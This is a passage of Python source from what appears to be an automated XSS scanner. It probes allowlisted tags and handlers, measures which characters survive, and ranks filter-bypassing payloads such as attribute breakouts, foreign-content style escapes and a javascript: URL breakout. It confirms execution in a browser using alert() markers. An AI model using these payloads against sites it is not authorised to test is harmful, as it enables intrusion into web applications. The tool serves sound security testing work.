        if self._allowlist_handler:
            return self._allowlist_handler
        for event in _EVENT_CANDIDATES:
            if event in _NESTED_ANIMATOR_EVENTS and tag not in _SVG_ANIMATORS:
                # An animation event declared on a container is not the thing
                # the filter is vetting: probe the animator itself, nested so
                # the parser keeps it, and let the payload builder wrap it.
                for child in _SVG_ANIMATORS:
                    probe = f"<svg><{child} ixp{marker} {event}=alert(1)></svg>"
                    st, body, _h, _f = await self._inject(
                        client, target, param, probe
                    )
                    if st == 0 or not body:
                        continue
                    if probe in body:
                        self._log(
                            f"allowlist {param}: handler {event} accepted "
                            f"on <{child}>",
                            "info",
                        )
                        return event
                continue
            probe = f"<{tag} ixp{marker} {event}=alert(1)>"
            st, body, _h, _f = await self._inject(client, target, param, probe)
            if st == 0 or not body:
                continue
            if probe in body:
                self._log(f"allowlist {param}: handler {event} accepted", "info")
                return event
            if st >= 400:
                # The filter rejected the whole request: keep walking the list.
                continue
        return ""

    async def _probe_payload(
        self,
        client: HttpClient,
        target: ScanTarget,
        param: str,
        payload: str,
        ctx: ContextAnalysis,
        filters: List[FilterType],
    ) -> ProbeOutcome:
        st, body, hdrs, final_url = await self._inject(client, target, param, payload)
        out = evaluate_response(
            url=final_url or target.url,
            param=param,
            method=target.method,
            payload=payload,
            status=st,
            body=body,
            headers=hdrs,
            context=ctx.context,
            filters=filters,
        )
        if out.finding:
            out.finding.waf = next(
                (f.label for f in filters if f.value.startswith("waf_")), ""
            )
            out.finding.marker = mark_of(payload)
            out.finding.notes.append(f"encoding_layer={out.decoding_layer}")
            # The body the scanner itself assembled, so the report can replay
            # it. A GET has none, and a body mixing in a per-session token is
            # still recorded - ``reproduce_command`` says what to replace.
            if target.method.upper() != "GET" and target.data:
                out.finding.request_body = dict(target.data)
            if ctx.tag_name:
                out.finding.notes.append(
                    f"injected inside <{ctx.tag_name}"
                    + (f" {ctx.attr_name}" if ctx.attr_name else "")
                    + ">"
                )
        return out

    async def _inject(
        self, client: HttpClient, target: ScanTarget, param: str, value: str
    ):
        st, body, headers, final = await client.inject(
            target.url,
            param,
            value,
            method=target.method,
            base_data=target.data,
        )
        if (
            st < 400
            or "://" in value
            or value.startswith(("http", "//"))
            # A whole-record validator rejects on a *required* sibling field,
            # and no shape of this value will change that. Retrying there is a
            # second request, and on a slow handler it is the whole budget of
            # the parameter - the ladder then never gets to run. Diagnostic
            # values stay unwrapped: on a POST only a wrapped (scheme-shaped)
            # value should be retried, and only when the handler answers 2xx
            # to a well-formed record.
            or target.method.upper() != "GET"
            or not _INJECTABLE_PROBE.match(value)
        ):
            return st, body, headers, final
        # A field with its own validator (a "Website" input, an avatar URL) does
        # not reject the characters - it rejects the *shape*. The sink is still
        # behind it, so the value is re-sent inside a URL: the payload survives
        # verbatim and the field accepts that it is a link.
        wrapped = _URL_SHAPE.format(value=value)
        st2, body2, headers2, final2 = await client.inject(
            target.url,
            param,
            wrapped,
            method=target.method,
            base_data=target.data,
        )
        # Whatever the retry answered is the field's answer: a field that
        # accepts the wrapped value is reachable, and reporting the original 400
        # would make the caller abandon a parameter the target just stored.
        if st2:
            return st2, body2, headers2, final2
        return st, body, headers, final

    async def _measure_chars_at(
        self,
        client: HttpClient,
        target: ScanTarget,
        param: str,
        uid: str,
        canary_body: str,
        probe_body: str,
        canary: str,
        probe: str,
        hit,
        result=None,
    ) -> Dict[str, str]:
        """Measure metacharacter survival at the chosen injection point.
        Only the characters that decide the payload shape are probed: the
        delimiter that would close the context plus the characters a breakout
        needs. Each is sent alone so a surviving delimiter cannot destroy the
        region before it is read.

        The echo is addressed by *rank*, not by offset: a probe request produces
        its own document, and the injection point of interest is the one at the
        same position in the list of reflections as the canary echo we chose.
        When the rank count differs, the value changed the parse tree and the
        measurement is skipped rather than attributed to the wrong echo.
        """
        needed = _chars_that_matter(hit.context, hit)
        if not needed:
            return {}
        rank = _reflection_rank(canary_body, canary, hit.chosen_pos)
        if rank is None:
            return {}
        verdicts: Dict[str, str] = {}
        for ch in needed:
            payload = single_char_probe(uid, ch)
            _st, body, _hdrs, _fin = await self._inject(client, target, param, payload)
            anchor = _nth_occurrence(body or "", f"S{uid}A", rank)
            verdict = measure_single_char(param, uid, ch, body or "", anchor)
            verdicts[ch] = verdict
        return verdicts

    # ------------------------------------------------------------------
    # fragment / DOM
    # ------------------------------------------------------------------

    async def _scan_fragment(
        self,
        client: HttpClient,
        target: ScanTarget,
        result: ScanResult,
        lock: asyncio.Lock,
    ) -> None:
        # DOM XSS lives in the script that reads the fragment, which portals
        # frequently keep in a framed document. Analyse the page that actually
        # holds the hash→sink flow, not only the wrapper.
        pages = [target.url]
        framed = f"{target.url.rstrip('/')}/frame"
        if framed not in pages:
            pages.append(framed)

        st = body = None
        analysed_url = target.url
        finding = None
        for url in pages:
            st, body, _, final_url = await client.inject(url, "#fragment", "1", method="GET")
            if not (st and body):
                continue
            analysed_url = final_url or url
            finding = fragment_dom_finding(
                analysed_url, body, marker=make_marker(str(id(target))[-8:])
            )
            if finding:
                break

        if not finding:
            async with lock:
                result.diagnoses.append(
                    BlockDiagnosis(
                        reason=BlockReason.NO_REFLECTION,
                        status=st or 0,
                        detail=f"fragment on {target.url} - no hash-to-sink pattern",
                    )
                )
            return

        await self._confirm_with_browser(finding, ContextAnalysis(
            context=InjectionContext.URL_FRAGMENT
        ))
        if not finding.browser_confirmed:
            finding.evidence += " | static_dom_only"
            finding.verified_by = "static"
            finding.confidence = min(finding.confidence, 0.8)

        async with lock:
            if self._add(result, finding):
                self._report_finding(finding, ContextAnalysis(context=InjectionContext.URL_FRAGMENT))

    # ------------------------------------------------------------------
    # browser confirmation
    # ------------------------------------------------------------------

    async def _confirm_with_browser(
        self, finding: XSSFinding, ctx: ContextAnalysis, marker: str = ""
    ) -> None:
        if not self.config.use_browser or not self.browser.available:
            return
        if finding.method.upper() != "GET" or not finding.url:
            return

        # CSP pre-gate. When the finding's own page carries an *enforced* strict
        # CSP, no inline payload the scanner injects - a handler, an inline
        # <script>, a javascript: URL, eval() - can execute there, so a browser
        # navigation can only time out its way to the same "no execution"
        # verdict. On a real site that is several 12s timeouts per finding spent
        # to learn nothing. Skip it, record the enforcing directive, and let the
        # reclassification turn it into an explained CSP-mitigated lead. A
        # Report-Only policy blocks nothing and is deliberately not gated here.
        csp = await self._page_csp(finding.url)
        if csp is not None and getattr(csp, "enforced_strict", False):
            self._csp_gated_ids.add(id(finding))
            src = getattr(csp, "effective_script_src", "") or "'none'"
            finding.evidence = (
                f"{finding.evidence} | csp-strict: enforced script-src {src} "
                f"blocks inline execution - browser confirmation skipped"
            )
            self._log(
                f"csp-strict - skipping browser confirmation for "
                f"{finding.parameter or '(fragment)'} (enforced script-src: {src[:60]})",
                "info",
            )
            return

        marker = marker or finding.marker or mark_of(finding.payload)
        base = finding.url.split("#")[0]
        # Fragment payloads are refuted in order: a gadget loader takes a script
        # URL, not markup, so the optimistic candidate rarely fires first.
        candidates: List[str] = []
        for payload in [finding.payload] + list(finding.payload_candidates or []):
            # A candidate without the marker cannot prove it executed: any
            # dialog on the page would be accepted, and a payload that breaks
            # the document (a broken handler) can wedge the page instead.
            if payload and mark_of(payload) and payload not in candidates:
                candidates.append(payload)
        if finding.payload not in candidates:
            candidates.insert(0, finding.payload)
        # The ladder can produce several payloads for the same sink. Each one
        # costs a page load, and a page with a hanging sub-resource makes that
        # load wait out the whole browser timeout - four of them are minutes of
        # the scan's budget spent on a sink that was already answered. The
        # first candidates are the ones the echo evidence ranked highest, so a
        # short list is the better trade.
        candidates = candidates[:3]

        br = None
        is_fragment = ctx.context == InjectionContext.URL_FRAGMENT
        # ``#fragment`` is the *name* of a pseudo-parameter invented for the URL
        # hash. A finding attributed to it is delivered as a fragment; a finding
        # for a real parameter that the page's own script reads must be
        # delivered into that parameter, not appended as ``#fragment=…`` to a URL
        # that then loses the value the page needs to render at all.
        owns_parameter = bool(finding.parameter) and not _is_fragment_name(
            finding.parameter
        )
        # A *seeded* finding names its source, not a URL parameter: the source is
        # ``localStorage``, ``window.name`` or ``document.referrer``. Writing it
        # into the query string would ask the page for a parameter it never
        # reads, and the value would never reach the sink. Those are proven by
        # the seed alone, against the page's own URL.
        seeded = bool(finding.seeds)
        if owns_parameter and not seeded:
            is_fragment = False
        # Each candidate needs its own URL: the fragment is appended, the query
        # parameter is substituted in the original URL.
        param = finding.parameter

        for payload in candidates:
            if seeded:
                url = finding.url
            elif is_fragment:
                url = f"{base}#{payload}"
            else:
                # ``base`` already carries the finding's own payload, so the
                # parameter is replaced rather than appended to an existing copy.
                url = _swap_query_param(base, param, payload, raw="%" in payload)
            # Seeds are per-payload: the source value *is* the payload, so it
            # must be re-derived for every candidate the ladder tries.
            seeds = (
                source_seed(finding.parameter, payload, finding.url)
                if finding.seeds
                else {}
            )
            # ``confirm`` bounds itself from the inside, but a wedged browser
            # never gets that far. The deadline here is what makes one bad page
            # unable to freeze the scan.
            try:
                br = await asyncio.wait_for(
                    self.browser.confirm(
                        url,
                        context_hint=ctx.context.value,
                        payload=payload,
                        marker=marker,
                        kind="source" if finding.seeds else "reflected",
                        **seeds,
                    ),
                    timeout=_CONFIRM_DEADLINE,
                )
            except asyncio.TimeoutError:
                self._log("browser confirm stalled - moving on", "debug")
                break
            if br.confirmed:
                # Adopt the payload that actually fired, not the optimistic one.
                finding.payload = payload
                finding.url = url
                break

        if br is not None and br.confirmed:
            finding.browser_confirmed = True
            finding.verified_by = "browser"
            # A dialog that echoes our unique marker is causal proof; a bare
            # dialog is still evidence but the page may have fired it itself.
            finding.confidence = 0.97 if br.marker_echoed else 0.85
            finding.trigger = br.trigger
            finding.evidence = (
                f"{finding.evidence} | browser:{br.detail}"
                + (f" [{br.dialog_message[:80]}]" if br.dialog_message else "")
            )
            self._log(f"browser CONFIRMED ({br.trigger}: {br.detail})", "vuln")
        else:
            detail = br.detail if br is not None else "no_candidate"
            self._log(f"browser no execution ({detail})", "debug")

    # ------------------------------------------------------------------
    # bookkeeping
    # ------------------------------------------------------------------

    def _add(self, result: ScanResult, finding: XSSFinding) -> bool:
        if not _is_new_finding(result.findings, finding):
            return False
        result.findings.append(finding)
        return True

    def _phase(self, name: str, total: Optional[int] = None) -> None:
        if self.view:
            self.view.phase(name, total)

    def _report_finding(self, finding: XSSFinding, ctx: ContextAnalysis) -> None:
        if self.view and not self._mute:
            self.view.finding(finding)
            return
        cvss = finding.cvss
        self._log(
            f"VULN  {finding.verified_label}  {finding.severity.value.upper()} "
            f"cvss={cvss['score']}  {finding.vulnerability_type}  "
            f"param={finding.parameter}  ctx={finding.context.value}",
            "vuln",
        )
        self._log(f"      {finding.url}", "vuln_detail")
        self._log(f"      payload: {finding.payload[:160]}", "vuln_detail")

    def _log(self, msg: str, level: str = "info") -> None:
        # ``silent`` is "findings only", so vuln lines survive it. A stream that
        # must stay machine-readable sets ``mute`` instead, which drops all of it.
        if getattr(self, "_mute", False):
            return
        if getattr(self, "view", None):
            self.view.log(msg, level)
            return
        if self.config.silent and level not in ("vuln", "vuln_detail"):
            return
        if level == "debug" and not self.config.verbose:
            return
        colors = {
            "title": Fore.MAGENTA + Style.BRIGHT,
            "info": Fore.CYAN,
            "warn": Fore.YELLOW,
            "error": Fore.RED,
            "vuln": Fore.GREEN + Style.BRIGHT,
            "vuln_detail": Fore.GREEN,
            "debug": Style.DIM,
        }
        prefix = {
            "title": "[*] ",
            "info": "[+] ",
            "warn": "[!] ",
            "error": "[-] ",
            "vuln": "[>] ",
            "vuln_detail": "    ",
            "debug": "    ",
        }.get(level, "")
        c = colors.get(level, Fore.WHITE)
        print(f"{c}{prefix}{msg}{Style.RESET_ALL}")


# ----------------------------------------------------------------------
# pure helpers
# ----------------------------------------------------------------------


def _uid(seed: str) -> str:
    return hashlib.md5(seed.encode()).hexdigest()[:8]


def _contains(body: str, needle: str) -> bool:
    if not body:
        return False
    return needle in body or needle.lower() in body.lower()


def _attribute_shortcut_payloads(marker: str, quote: str) -> List[str]:
    """Values that leave a URL attribute and declare a handler on its element.

    The value is inside ``href='…'`` (or ``"…"``), so the first quote closes the
    attribute. The handler that follows is called with backticks: any further
    ``'`` / ``"`` would end the attribute again.

    Labels are stripped before a payload is accepted, and ``<a href>`` is one of
    the elements that loses them on its way into the accessibility tree, so
    ``accesskey`` does not survive on it. ``autofocus`` does: the page focuses
    the element itself, which fires ``onfocus`` without a click or a keystroke.
    It is tried first for that reason; ``accesskey`` remains for the element a
    label does not reach.

    Both readings of the leftover document are tried. The page's own closing
    quote may become a stray character before ``>``, or it may end the handler
    value itself; only the browser can say which, and a payload that gets it
    wrong is inert rather than wrong.
    """
    call = f"alert(`{marker}`)"
    return [
        f"{quote}autofocus onfocus={call} x={quote}",
        f"{quote}autofocus onfocus={quote}{call}{quote} x={quote}",
        f"{quote}accesskey={quote}x{quote}onclick={call}",
        f"{quote}accesskey={quote}x{quote}onclick={quote}{call}",
        f"{quote}accesskey={quote}x{quote}onclick={quote}{call}{quote} x={quote}",
    ]


# The app escapes the quote by prefixing a backslash: a value that already ends
# in exactly one backslash yields ``\\'`` - an even run, so the quote that
# follows closes the literal. Two backslashes become an odd run and stay inert.
_ESCAPE_BREAKOUT = re.compile(r"(?<!\\)\\['\"]")


def _needs_blocked_chars(payload: str, blocked: set, script_escape_blocked: set) -> bool:
    """True when *payload* cannot run because it needs a character that is dead.

    Presence of the character is not the whole question. A breakout consumes a
    quote at the *parser* level: the app encodes ``'`` to ``&#39;``, but the
    payload's own quote is what ends the literal, and the browser then reads the
    encoded ones as data. Only the characters the payload needs as *syntax*
    count, so a form that is a genuine breakout is exempt from the delimiter it
    breaks - the same rule ``_char_filter`` applies.
    """
    problem = script_escape_blocked if "</script" in payload.lower() else blocked
    if not problem:
        return False
    # An interpolation needs no delimiter at all: ``${alert(…)}}`` is evaluated
    # in place inside the template, so a parameter that blocks the quote and
    # both angle brackets still runs it. Judging it by characters it never uses
    # discarded the one payload the context actually accepts.
    if re.search(r"\$\{[^}]*\}", payload):
        return False
    needed = set(payload) & problem
    if not needed:
        return False
    if needed <= {"'", '"'} and (
        _ESCAPE_BREAKOUT.search(payload)
        or re.search(r"""["']\s*>|<[a-zA-Z]""", payload)
        or "accesskey" in payload.lower()
        or re.search(r"\bimport\s*\(", payload)
    ):
        # The quote is the breakout's own delimiter, supplied by the app's
        # encoder; the payload never needed to carry it verbatim.
        return False
    return True


# Contexts where the HTML parser reads the value as text: only markup changes
# that, so a payload has to be able to open or close a tag.
_TEXT_CONTEXTS = frozenset(
    {
        InjectionContext.HTML_TEXT,
        InjectionContext.HTML_COMMENT,
        InjectionContext.TEXTAREA,
        InjectionContext.TITLE,
        InjectionContext.RAWTEXT_XMP,
        InjectionContext.RAWTEXT_IFRAME,
        InjectionContext.RAWTEXT_NOEMBED,
        InjectionContext.RAWTEXT_NOFRAMES,
        InjectionContext.NOSCRIPT,
    }
)


def _inert_as_text(payload: str, ctx: ContextAnalysis) -> bool:
    """True when *payload* can only ever be displayed, never executed.

    ``1;alert(1)`` echoed between two tags is a sentence: no filter behaviour
    turns it into code. Anything that could still become a ``<`` after a decode
    (entity, percent, backslash escape, non-ASCII lookalike) or that a template
    engine could evaluate (``{``) is kept, and so is everything when the value
    is echoed more than once, because the other echo may sit in a script.
    """
    if ctx.context not in _TEXT_CONTEXTS or ctx.reflections != 1:
        return False
    return payload.isascii() and not any(c in payload for c in "<&%\\{")


def _viable_candidates(
    payloads: List[str], ctx: ContextAnalysis, limit: int = 8
) -> List[str]:
    """Payloads from *payloads* whose characters can actually survive.

    The character probe measured what this parameter passes through. A
    candidate that needs a blocked character cannot execute no matter how
    faithfully it reflects, so it is dropped instead of spending a browser
    navigation. An *encoded* character is equally unusable inside markup: it
    arrives as ``&lt;``, which the parser reads as text, not as a tag.

    Survivors are ranked by *technique robustness* before order is kept:
    a ``||`` expression needs no closing parenthesis and completes whatever
    literal wraps it, so it outranks a ``');`` breakout on any parameter the
    server may be truncating or the page may be chaining.
    """
    probe = getattr(ctx, "char_probe", None)
    blocked = set(getattr(probe, "blocked_chars", set()) or set()) if probe else set()
    blocked |= set(getattr(probe, "encoded_chars", {}) or {}) if probe else set()
    # ``>`` is not needed by a script-block escape: the parser ends the script
    # at ``</script>`` and the element it opens may stay unclosed until the
    # document ends. A server that escapes ``>`` therefore still has this one
    # route, and requiring the character would discard it.
    script_escape_blocked = blocked - {">"}

    def rank(p: str) -> int:
        # Template interpolation: evaluated in place, needs neither a closing
        # quote nor an angle bracket, so it survives a filter that kills both.
        if re.search(r"\$\{[^}]*\}\s*$", p):
            return -1
        # The escape is the breakout: the app adds its backslash *after*
        # copying the value, so a value ending in one backslash becomes an even
        # run and the quote that follows really ends the literal. Two
        # backslashes become an odd run and stay inert, so this ranks only the
        # one-backslash form.
        if _ESCAPE_BREAKOUT.search(p):
            return -1
        # Ending the script block escapes the JS string wherever the quote was
        # escaped, so it is the only form that reaches the parser on a server
        # that backslash-escapes quotes. It must not be buried under the plain
        # quote breakouts, which that same escaping makes inert.
        if "</script" in p.lower():
            return 0
        # Comma expression that re-opens the literal: the enclosing call stays
        # valid and our code runs beside it.
        if re.search(
            r"""["']\s*,\s*(?:alert|prompt|confirm)\s*\([^)]*\)\s*,\s*["']""", p, re.I
        ):
            return 0
        # Same technique, shorter tail.
        if re.search(
            r"""["']\s*,\s*(?:alert|prompt|confirm)\s*(?:\(|`)""", p, re.I
        ):
            return 1
        # Short-circuit: needs no closing parenthesis.
        if re.search(r"(?:\|\||&&)\s*(?:alert|prompt|confirm)", p, re.I):
            return 2
        # Module import: an execution primitive that carries no ``alert``, no
        # ``<``, no ``>`` and no backtick. Where a lab encodes all of those and
        # escapes the quote, it is the only form that still reaches code.
        if re.search(r"\bimport\s*\(", p):
            return 2
        # Element or attribute breakout.
        if re.search(r"""["']\s*>|<[a-zA-Z]""", p):
            return 3
        # Anything else that at least carries a call.
        if re.search(r"(?:alert|prompt|confirm)\s*(?:\(|`)", p, re.I):
            return 4
        return 5

    viable = [
        p
        for p in payloads
        if not _needs_blocked_chars(p, blocked, script_escape_blocked)
        and not _inert_as_text(p, ctx)
    ]
    survivor_sorted = sorted(viable, key=rank)  # stable within a rank
    # Every rank class exists because the parameter may be handled in a way the
    # previous one cannot survive. Spending all the slots inside the first class
    # therefore means a class that is *the* answer here is never tried - a page
    # that escapes the quote has no use for the plain-quote breakouts, and the
    # next slot is gone. The head of the list is a spread over the distinct
    # techniques, in rank order; the remainder fills the budget as before.
    ordered: List[str] = []
    seen_ranks: set = set()

    def technique(p: str) -> str:
        """Group key: two values that only differ in decoration share a key."""
        if "accesskey" in p.lower():
            return "shortcut"
        if re.search(r"\$\{[^}]*\}", p):
            # Interpolation: the template evaluates it in place.
            return "interpolation"
        if "javascript:" in p.lower() or "data:" in p.lower():
            return "url"
        if re.search(r"\bimport\s*\(", p):
            # Needs no ``alert``: the module request is the proof that the code
            # ran, and it survives the encodings that disarm the other forms.
            return "import"
        if _ESCAPE_BREAKOUT.search(p):
            return "backslash"
        if "</script" in p.lower():
            return "script_end"
        if re.search(r"\|{2}|&&", p):
            return "short_circuit"
        if re.search(r"""["']\s*,\s*(?:alert|prompt|confirm)""", p, re.I):
            return "comma"
        if re.search(r"""["']\s*>|<[a-zA-Z]""", p):
            return "markup"
        if "atob" in p or "fromCharCode" in p:
            return "obfuscated"
        if re.search(r"""["']\s*[-(]""", p):
            return "quote"
        return "bare"

    for p in survivor_sorted:
        key = technique(p)
        if key in seen_ranks:
            continue
        seen_ranks.add(key)
        ordered.append(p)
        if len(ordered) >= limit:
            break
    for p in survivor_sorted:
        if len(ordered) >= limit:
            break
        if p not in ordered:
            ordered.append(p)
    return ordered[:limit]


def _js_string_open_at(js: str, value: str) -> str:
    """Return the quote of the JS string literal open where *value* starts.

    ``""`` means the value sits in code rather than in a string. A backslash
    escape inside a string is honoured, so ``'it\\'s'`` does not terminate it.
    """
    pos = js.find(value)
    if pos < 0:
        return ""
    open_quote = ""
    i = 0
    while i < pos:
        ch = js[i]
        if open_quote:
            if ch == "\\":
                i += 2
                continue
            if ch == open_quote:
                open_quote = ""
        elif ch in ("'", '"', "`"):
            open_quote = ch
        i += 1
    return open_quote


def _js_url_payload(marker: str, js_quote: str, prefix: str = "") -> str:
    """Break out of the string *js_quote* inside a ``javascript:`` URL.

    The page's own call is ``fetch('/x', {body:'VALUE'}).finally(…)``. Closing
    the string and the object literal leaves a statement position inside the
    argument list, and three things must then be true at once for the value to
    reach ``alert``:

    * the breakout survives the server-side filter, which anchors on ``&'``
      (a bare quote is rejected) and forbids a literal space (``/**/`` is used);
    * the exception path carries our marker into ``onerror``, which is called
      with the thrown value as its first argument - hence ``throw`` with a
      keyword argument, not a plain call;
    * the string and object are re-opened at the end so the page's own
      ``}).finally(…)`` stays syntactically valid and the link still renders.

    The payload keeps its dangerous characters percent-encoded (``=``, ``'``,
    ``+``): this filter inspects the raw query before URL-decoding, so the only
    form it accepts is the encoded one, and the browser decodes it a second time
    when it evaluates the pseudo-URL. ``_swap_query_param`` preserves ``%XX``
    sequences, so they arrive exactly as written here.
    """
    q = "%27" if js_quote != '"' else "%22"
    lit = f"{q}{marker}{q}"
    # *prefix* is the value the page already accepted (its own id shape); the
    # ``&'`` sequence is what the filter permits as a quote opener.
    head = f"{prefix}&'" if prefix else "&'"
    # window+'' forces a string so the object's overridden toString is reachable;
    # the trailing `,{x:'` re-opens the property so the closing brace balances.
    return (
        f"{head}}},x=x=%3E{{throw/**/onerror=alert,{lit}}},toString=x,"
        f"window%2b{q}{q},{{x:{q}"
    )


def _swap_query_param(
    url: str, param: str, value: str, raw: bool = False
) -> str:
    """Return *url* with query parameter *param* set to *value*, encoded.

    A value that is already percent-encoded - a DOM payload has to carry
    ``%09`` for a tab and ``%22`` for a quote, because the page rebuilds it
    from ``location.search`` - must reach the wire with those bytes intact.
    Re-quoting would turn ``%09`` into ``%2509`` and the payload would arrive
    as literal text.

    ``raw=True`` inserts the value untouched, for a payload that was written
    against a filter reading the *undecoded* query string (a ``javascript:``
    breakout needs ``'``, ``=`` and ``+`` exactly as authored).
    """
    parsed = urlparse(url)
    keep = [
        (k, v) for k, v in parse_qsl(parsed.query, keep_blank_values=True) if k != param
    ]
    if raw:
        pairs = [f"{quote(k, safe='')}={v}" for k, v in keep]
        pairs.append(f"{quote(param, safe='')}={value}")
        return urlunparse(parsed._replace(query="&".join(pairs)))
    pairs = keep + [(param, value)]
    query = urlencode(pairs)
    if "%" in value:
        query = query.replace("%25", "%")
    return urlunparse(parsed._replace(query=query))


def _snippet(body: str, needle: str, window: int = 60) -> str:
    if not body or not needle:
        return ""
    idx = body.find(needle)
    if idx == -1:
        idx = body.lower().find(needle.lower())
    if idx == -1:
        return ""
    start = max(0, idx - window)
    end = min(len(body), idx + len(needle) + window)
    return body[start:end].replace("\n", " ")


def _reflection_rank(html: str, needle: str, pos: int) -> Optional[int]:
    """Position of the reflection at *pos* in the ordered list of reflections.

    Lets a follow-up request address "the second echo" without needing the two
    documents to share offsets.
    """
    positions = [m.start() for m in re.finditer(re.escape(needle), html or "")]
    if pos not in positions:
        return None
    return positions.index(pos)


def _nth_occurrence(html: str, needle: str, rank: Optional[int]) -> Optional[int]:
    """Offset of the *rank*-th occurrence of *needle* (0-based), or ``None``."""
    if rank is None or not html or not needle:
        return None
    hits = [m.start() for m in re.finditer(re.escape(needle), html)]
    if rank >= len(hits):
        return None
    return hits[rank]


def _chars_that_matter(ctx: InjectionContext, hit) -> List[str]:
    """Characters whose survival decides the payload shape for this context.

    Deliberately context-driven rather than a blanket list: in an HTML
    attribute the only question is whether the delimiter can be closed, and
    what can be introduced after it; in a JS string it is the quote and the
    backslash; in a URL the scheme separators. Probing characters that cannot
    change the answer wastes a request per parameter.
    """
    c = ctx
    if c in (
        InjectionContext.HTML_ATTR_DOUBLE,
        InjectionContext.HTML_ATTR_SINGLE,
    ):
        # Both quotes: one closes the attribute, the other is what the JS
        # argument inside the injected handler will be written with. A page
        # that encodes the apostrophe only in its text node reports it as
        # encoded for the whole body, and that verdict then removes every
        # payload whose ``alert('…')`` needs it.
        return sorted({hit.quote_char or '"', "'", '"', "<", ">"})
    if c == InjectionContext.HTML_ATTR_UNQUOTED:
        return [" ", "'", '"', "<", ">"]
    if c in (InjectionContext.HTML_TEXT, InjectionContext.HTML_COMMENT,
             InjectionContext.TITLE, InjectionContext.TEXTAREA):
        return ["<", ">"]
    if c in (InjectionContext.JS_STRING_SINGLE, InjectionContext.JS_STRING_DOUBLE,
             InjectionContext.JS_TEMPLATE):
        return [hit.payload_quote or "'", "\\", "</", "<"]
    if c == InjectionContext.JS_IN_ATTR:
        return [hit.payload_quote or "'", "(", "\\"]
    if c == InjectionContext.HTML_ATTR_HREF:
        return [":", "<", ">"]
    if c == InjectionContext.JS_CODE:
        return ["(", "=", ";"]
    return []


def _merge_char_probe(
    base, param: str, verdicts: Dict[str, str]
):
    """Apply per-point verdicts over the stacked probe's body-wide guess."""
    allowed = set(base.allowed_chars)
    blocked = set(base.blocked_chars)
    encoded = dict(base.encoded_chars)
    for ch, verdict in verdicts.items():
        allowed.discard(ch)
        blocked.discard(ch)
        encoded.pop(ch, None)
        if verdict == "allowed":
            allowed.add(ch)
        elif verdict == "encoded":
            encoded[ch] = ch
        elif verdict == "escaped" and ch in _CHAR_ENTITY:
            # A backslash-prefixed delimiter is not gone: the app escaped it
            # after reading the input, so its HTML entity arrives afterwards and
            # the browser turns it back into the real character. The *named*
            # entity is what survives here: on a lab that backslash-escapes the
            # apostrophe, ``&apos;`` reaches the handler as a bare quote while
            # the numeric spellings are dropped outright.
            encoded[ch] = _CHAR_ENTITY[ch]
        elif verdict == "escaped":
            # Every other character is simply inert behind the backslash: there
            # is no entity that turns ``\(`` into ``(``. Counting it as a
            # workaround is a trap - the payload builder would then be handed a
            # character it cannot actually emit, and spend its whole request
            # budget on candidates that could never run.
            blocked.add(ch)
        elif verdict == "blocked":
            blocked.add(ch)
    return CharProbeResult(
        param=param,
        reflected=base.reflected,
        allowed_chars=allowed,
        blocked_chars=blocked,
        encoded_chars=encoded,
        raw_reflection=base.raw_reflection,
    )


def _allowlist_payloads(
    tag: str, event: str, marker: str, ctx: "ContextAnalysis"
) -> List[str]:
    """Payloads built from the elements this target actually accepts.

    Ordered so the first candidate closes the context it lands in: a target
    that blocks ``<img>`` still lets ``<math>`` open foreign content, and a
    nested ``<style>`` inside it puts the parser in a text state where a plain
    ``<xss onfocus=…>`` becomes a real element again. Handlers are whatever the
    probe found rather than a fixed one, because an allowlist that permits
    ``onbeforetoggle`` almost never permits ``onerror``.
    """
    call = f"alert('{marker}')"
    focusable = f'<{tag} tabindex=1 autofocus {event}="{call}">'
    out: List[str] = []

    if ctx.context in (
        InjectionContext.HTML_ATTR_DOUBLE,
        InjectionContext.HTML_ATTR_SINGLE,
        InjectionContext.HTML_ATTR_UNQUOTED,
    ):
        q = ctx.quote_char or '"'
        out.append(f"{q} tabindex=1 autofocus {event}={call} x={q}")

    if tag in ("math", "svg"):
        # Foreign content accepts <style>, whose contents are raw text until
        # "</style>"; a permitted sibling element therefore escapes the filter
        # that was applied to the original tag list.
        out += [
            f"<{tag}><style><xss tabindex=1 autofocus {event}={call}></style>",
            f"<{tag}><mtext><style><xss tabindex=1 autofocus {event}={call}></style>",
            f"<{tag}><mtext><table><mglyph><style><xss tabindex=1 autofocus {event}={call}></style>",
            f"<{tag}><style><img src=x onerror={call}></style>",
        ]

    # Events that only exist in combination with another attribute: without the
    # companion, an accepted handler is dead code and the browser never calls
    # it, which looks exactly like a blocked one.
    if event in _NESTED_ANIMATOR_EVENTS:
        # The animator fires inside its container, so the accepted tag is the
        # wrapper: put the child where the browser will actually animate it.
        # ``<animate>`` needs a target attribute to run; ``<set>`` and
        # ``<animatetransform>`` start from the attribute alone.
        wrapper = tag if tag in ("svg", "math") else "svg"
        for child in _SVG_ANIMATORS + ("set",):
            if child == "animate":
                # <animate> only starts once it has an attribute to drive;
                # without one it is inert and the handler never fires.
                out.append(
                    f"<{wrapper}><animate attributeName=x dur=5s {event}={call}>"
                    f"</{wrapper}>"
                )
                out.append(
                    f"<{wrapper}><animate attributeName=x dur=5s {event}={call}>"
                    f"</animate></{wrapper}>"
                )
                continue
            out.append(f"<{wrapper}><{child} {event}={call}></{wrapper}>")
            out.append(
                f"<{wrapper}><{child} {event}={call}></{child}></{wrapper}>"
            )

    companions = {
        "onbeforetoggle": ["popover", "popover=auto"],
        "oncontentvisibilityautostatechange": ["style=content-visibility:auto"],
        "onscrollend": ["style=overflow:auto;height:1px", "tabindex=1"],
        "ontoggle": ["open"],
    }.get(event, [])
    for extra in companions:
        out.append(f"<{tag} {extra} {event}={call}>")
        out.append(f'<{tag} {extra} tabindex=1 autofocus {event}="{call}">')

    out += [
        focusable,
        f"<{tag} {event}={call}>",
        f"<{tag} id=ixp tabindex=1 autofocus {event}={call}>",
        f'<{tag} title="x" {event}={call}>',
    ]
    # Dedupe while preserving order.
    seen: set = set()
    return [p for p in out if not (p in seen or seen.add(p))]


_LOGIN_PATH = re.compile(
    r"(?:^|/)(?:login|log-in|signin|sign-in|auth|session/new|users/sign_in)(?:[/?#]|$)",
    re.I,
)
_LOGIN_HINTS = ("password", "passwd", "pass")


def _is_login_redirect(requested: str, final: str) -> bool:
    """True when *requested* was answered by a login page at another path.

    A redirect to the *same* path (a trailing-slash normalisation, a redirect to
    ``?id=``) is not a login: only a different path that reads as an
    authentication form counts.
    """
    if not requested or not final:
        return False
    try:
        a, b = urlparse(requested), urlparse(final)
    except Exception:
        return False
    if (a.hostname or "").lower() != (b.hostname or "").lower():
        return False
    if (a.path.rstrip("/") or "/") == (b.path.rstrip("/") or "/"):
